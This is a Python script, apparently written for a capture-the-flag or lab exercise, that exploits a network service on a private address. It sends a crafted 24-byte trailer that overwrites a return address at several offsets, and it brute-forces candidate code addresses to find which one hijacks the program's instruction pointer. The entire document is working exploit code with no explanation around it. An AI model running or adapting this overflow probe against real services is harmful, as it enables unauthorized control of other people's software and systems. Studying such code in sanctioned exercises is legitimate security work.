import socket
import struct
import time

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def check_rip(offset, target_addr):
    s = socket.socket()
    s.settimeout(1.0)
    try:
        s.connect(('172.31.102.101', 10132))
        recv_until(s, b'gateway> ')
        s.sendall(b'ping\n')
        recv_until(s, b'diagnostic message (line): ')
        s.sendall(b'hello\n')
        recv_until(s, b'send 24-byte diagnostic trailer:\n')

        payload = bytearray(24)
        payload[offset:offset+8] = struct.pack('<Q', target_addr)
        s.sendall(bytes(payload))
        
        # Must read pipeline flushed
        flushed = recv_until(s, b'pipeline flushed.\n')
        if b'pipeline flushed' not in flushed:
            s.close()
            return None

        # Now see if process is still alive and sends anything
        time.sleep(0.1)
        res = s.recv(1024)
        s.close()
        return res
    except Exception as e:
        s.close()
        return None

for off in [0, 8, 16]:
    print(f"Testing offset {off}...")
    for addr in range(0x401000, 0x401600, 0x10):
        res = check_rip(off, addr)
        if res:
            print(f"[FOUND!] offset={off}, addr={hex(addr)}: {repr(res)}")
